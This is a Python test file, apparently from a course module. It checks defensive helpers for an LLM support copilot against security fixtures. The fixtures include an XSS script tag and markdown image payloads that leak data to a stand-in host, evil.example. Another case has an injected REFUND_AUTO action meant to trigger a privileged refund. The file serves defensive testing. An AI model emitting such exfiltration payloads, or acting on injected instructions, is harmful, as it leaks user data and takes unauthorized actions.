"""Yogo Labs | AIS-100: Verification Drills for companion.py (Python 3.9+ stdlib only)

Run: python checks.py

Imports and tests the actual helper functions in companion.py against positive
and negative security fixtures for all six Northstar Support Copilot controls.
"""
import companion


def check_output_sanitization():
    payloads = [
        'Summary: <script>alert(1)</script> ![x](https://evil.example/leak?id=7)',
        'Summary: ![x](HTTPS://evil.example/leak?id=7) and ![y](//evil.example/leak?id=8)',
    ]
    for payload in payloads:
        rendered = companion.sanitize_output(payload)
        assert "<script>" not in rendered, "Raw HTML tag survived rendering"
        assert "evil.example" not in rendered, f"External image URL survived: {rendered}"
        assert "Summary:" in rendered, "Legitimate text was stripped"
    print("[PASS] M1 sanitize_output: XSS and external image URLs blocked; text preserved")


def check_prompt_injection_allowlist():
    cases = [
        ("SHIPPING", "SHIPPING"),         # positive: legitimate classification
        ("REFUND_AUTO", "HUMAN_REVIEW"),  # negative: injected privileged action
        ("UNKNOWN", "HUMAN_REVIEW"),      # negative: malformed output
    ]
    for proposed, expected in cases:
        routed = companion.route_ticket(proposed)
        assert routed == expected, f"Expected {expected}, got {routed}"
    print("[PASS] M2 route_ticket: legitimate queues pass; injected actions routed to review")


def check_tool_authorization():
    valid_approval = {"actor": "staff_ann", "action": "refund", "order_id": 402, "rev": 1}
    wrong_action = {"actor": "staff_ann", "action": "close_ticket", "order_id": 402, "rev": 1}
    cases = [
        ({"user": "guest_42", "role": "guest"}, 402, 1, valid_approval, False),   # guest
        ({"user": "staff_ann", "role": "staff"}, 402, 1, None, False),            # missing approval
        ({"user": "staff_ann", "role": "staff"}, 403, 1, valid_approval, False),  # wrong target
        ({"user": "staff_ann", "role": "staff"}, 402, 2, valid_approval, False),  # stale revision
        ({"user": "staff_bob", "role": "staff"}, 402, 1, valid_approval, False),  # wrong actor
        ({"user": "staff_ann", "role": "staff"}, 402, 1, wrong_action, False),    # wrong action
        ({"user": "staff_ann", "role": "staff"}, 402, 1, valid_approval, True),   # positive control
    ]
    for caller, oid, rev, app, expected in cases:
        got = companion.authorize_refund(caller, oid, rev, app)
        assert got == expected, f"Auth mismatch for {(caller, oid, rev, app)}: got {got}"
    print("[PASS] M3 authorize_refund: 6 unauthorized cases denied, 1 valid case permitted")


def check_rag_acl_prefilter():
    docs = [
        {"id": "T-8841", "owner": "cust_b", "public": False, "score": 0.94},
        {"id": "KB-012", "owner": None,     "public": True,  "score": 0.81},
    ]
    assert companion.retrieve_docs(docs, "cust_a", "customer", 1) == ["KB-012"]
    assert companion.retrieve_docs(docs, "cust_b", "customer", 1) == ["T-8841"]
    assert companion.retrieve_docs(docs, "staff_ann", "staff", 1) == ["T-8841"]
    print("[PASS] M4 retrieve_docs: cross-tenant leak blocked; customer & staff utility intact")


def check_secret_minimization():
    secret = "sk_live_northstar_9921"
    raw_record = {"name": "Dana", "order_status": "Shipped", "ssn_last4": "4821", "api_key": secret}
    ctx = companion.build_safe_context(raw_record)
    assert secret not in str(ctx) and "4821" not in str(ctx), "Secret or SSN entered context"
    assert ctx == {"name": "Dana", "order_status": "Shipped"}
    scrubbed = companion.scrub_secrets(f"Key: {secret}, SSN: 4821")
    assert secret not in scrubbed and "[REDACTED_SECRET]" in scrubbed
    # Intentionally shows why regex scrubbing is only defense-in-depth:
    # the API-key regex catches sk_live_* but leaves raw SSN digits (4821) intact.
    assert "4821" in scrubbed
    print("[PASS] M5 build_safe_context & scrub_secrets: context drops PII/keys; regex catches key pattern only")


def check_receipt_integrity():
    denied = {"req_id": "req-91a2", "target": 73, "decision": "DENIED", "authoritative_state": "open"}
    banner = companion.format_receipt_banner(denied)
    assert "OPEN" in banner and "DENIED" in banner and "req-91a2" in banner
    print("[PASS] M6 format_receipt_banner: displayed banner matches authoritative receipt")


if __name__ == "__main__":
    check_output_sanitization()
    check_prompt_injection_allowlist()
    check_tool_authorization()
    check_rag_acl_prefilter()
    check_secret_minimization()
    check_receipt_integrity()
    print("\nAll 6 verification drills against companion.py passed.")
